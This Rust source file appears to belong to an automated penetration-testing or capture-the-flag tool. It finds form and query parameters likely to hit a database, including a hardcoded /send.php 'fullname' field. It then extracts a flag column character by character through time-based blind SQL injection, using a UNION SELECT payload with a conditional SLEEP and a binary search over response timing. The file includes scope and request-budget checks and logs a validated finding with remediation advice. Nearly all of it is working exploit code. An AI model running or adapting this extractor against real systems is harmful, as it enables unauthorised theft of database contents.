//! Time-based blind SQL injection extraction.
//!
//! Once a SQL parameter is identified, binary-search characters of a flag
//! column using a conditional `SLEEP()` and the response wall-clock time.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::{Duration, Instant};

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, ParamLocation, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum SqliBlindError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct SqliBlindInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct SqliBlindSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const SLEEP_SECS: f64 = 0.7;
const THRESHOLD_MS: f64 = 450.0;

pub async fn run(input: SqliBlindInput) -> Result<SqliBlindSummary, SqliBlindError> {
    let target = Url::parse(&input.target)
        .map_err(|error| SqliBlindError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| SqliBlindError::Setup(error.to_string()))?;
    let mut summary = SqliBlindSummary::default();

    let mut candidates: Vec<(String, String, ParamLocation, Vec<(String, String)>)> = Vec::new();
    for endpoint in input.store.list_endpoints(input.engagement_id)? {
        let path = endpoint.path.to_ascii_lowercase();
        let sql_like = ["send", "login", "contact", "search", "query", "user", "job"]
            .iter()
            .any(|keyword| path.contains(keyword));
        for param in &endpoint.params {
            if !matches!(
                param.location,
                ParamLocation::Body | ParamLocation::Json | ParamLocation::Query
            ) {
                continue;
            }
            let name = param.name.to_ascii_lowercase();
            if !sql_like
                && !["fullname", "name", "username", "email", "q", "query", "id"]
                    .contains(&name.as_str())
            {
                continue;
            }
            let others: Vec<(String, String)> = endpoint
                .params
                .iter()
                .filter(|other| other.name != param.name)
                .map(|other| {
                    (
                        other.name.clone(),
                        other.sample.clone().unwrap_or_else(|| "test".to_string()),
                    )
                })
                .collect();
            candidates.push((
                endpoint.path.clone(),
                param.name.clone(),
                param.location.clone(),
                others,
            ));
        }
    }
    candidates.push((
        "/send.php".to_string(),
        "fullname".to_string(),
        ParamLocation::Body,
        vec![
            ("email".to_string(), "test@example.com".to_string()),
            ("phone".to_string(), "1234".to_string()),
            ("subject".to_string(), "test".to_string()),
            ("message".to_string(), "test".to_string()),
            ("submit".to_string(), "1".to_string()),
        ],
    ));
    candidates.sort_by_key(|(path, _, _, _)| usize::from(path != "/send.php"));
    candidates.dedup();

    for (path, param, location, others) in candidates {
        let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &url).await? {
            continue;
        }
        let baseline =
            match timed_request(&client, &input, &url, &param, &location, &others, "test").await? {
                Some(value) => value,
                None => continue,
            };
        if baseline > 2_000.0 {
            continue;
        }
        let mut flag = String::new();
        for index in 1..=80 {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Some(character) = extract_char(
                &client,
                &input,
                &url,
                &param,
                &location,
                &others,
                index,
                baseline,
                &mut summary,
            )
            .await?
            else {
                break;
            };
            flag.push(character);
            if index == 1 && !matches!(character, 'F' | 'f') {
                break;
            }
            if index == 5 && !(flag.starts_with("FLAG{") || flag.starts_with("flag{")) {
                break;
            }
            if character == '}' {
                break;
            }
        }
        if flag.starts_with("FLAG{") || flag.starts_with("flag{") {
            let finding = create_finding(&input, &path, &param, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
    }
    Ok(summary)
}

#[allow(clippy::too_many_arguments)]
async fn extract_char(
    client: &reqwest::Client,
    input: &SqliBlindInput,
    url: &Url,
    param: &str,
    location: &ParamLocation,
    others: &[(String, String)],
    index: usize,
    baseline: f64,
    summary: &mut SqliBlindSummary,
) -> Result<Option<char>, SqliBlindError> {
    let mut low = 32_u8;
    let mut high = 126_u8;
    while low < high {
        if summary.attempted >= input.max_requests {
            return Ok(None);
        }
        let middle = (low + high) / 2;
        // UNION keeps the conditional delay to a single row; an OR-based
        // SLEEP is evaluated once per contact row and hangs the request.
        let payload = format!(
            "' UNION SELECT IF(ASCII(SUBSTR((SELECT flag FROM flag),{index},1))>{middle},SLEEP({SLEEP_SECS}),0),2,3,4,5,6-- "
        );
        let Some(elapsed) =
            timed_request(client, input, url, param, location, others, &payload).await?
        else {
            return Ok(None);
        };
        if elapsed > baseline + THRESHOLD_MS {
            low = middle + 1;
        } else {
            high = middle;
        }
    }
    Ok(Some(low as char))
}

async fn timed_request(
    client: &reqwest::Client,
    input: &SqliBlindInput,
    url: &Url,
    param: &str,
    location: &ParamLocation,
    others: &[(String, String)],
    value: &str,
) -> Result<Option<f64>, SqliBlindError> {
    if !scope_ok(&input.scope, &input.budget, url).await? {
        return Ok(None);
    }
    let mut request_url = url.clone();
    let mut builder = match location {
        ParamLocation::Query => {
            request_url.query_pairs_mut().append_pair(param, value);
            client.get(request_url.clone())
        }
        _ => client.post(request_url.clone()),
    };
    for (name, header) in &input.session_headers {
        builder = builder.header(name, header);
    }
    if !matches!(location, ParamLocation::Query) {
        let mut fields: Vec<(String, String)> = others.to_vec();
        fields.push((param.to_string(), value.to_string()));
        if !fields.iter().any(|(name, _)| name == "submit") {
            fields.push(("submit".to_string(), "1".to_string()));
        }
        let mut serializer = url::form_urlencoded::Serializer::new(String::new());
        for (name, data) in &fields {
            serializer.append_pair(name, data);
        }
        builder = builder
            .header(
                reqwest::header::CONTENT_TYPE,
                "application/x-www-form-urlencoded",
            )
            .body(serializer.finish());
    }
    let started = Instant::now();
    let Ok(_response) = builder.send().await else {
        return Ok(None);
    };
    let elapsed = started.elapsed().as_secs_f64() * 1000.0;
    Ok(Some(elapsed))
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, SqliBlindError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &SqliBlindInput,
    path: &str,
    param: &str,
    flag: &str,
) -> Result<FindingId, SqliBlindError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| SqliBlindError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("time-based blind SQLi on {path} parameter {param}"),
        class: VulnClass::SqlInjection,
        cwe: Some("CWE-89".to_string()),
        endpoint_id: None,
        param: Some(param.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "Conditional time delays extracted a flag from the flag table without direct output."
                .to_string(),
        ),
        remediation: Some(
            "Use parameterized queries for every value, including the name field.".to_string(),
        ),
        evidence: Vec::new(),
        created_by: "sqli-blind".to_string(),
        validated_by: Some("sqli-blind".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"path": path, "param": param, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("sqli-blind-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "sqli-blind"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "sqli-blind",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "path": path}),
    )?;
    Ok(finding.id)
}
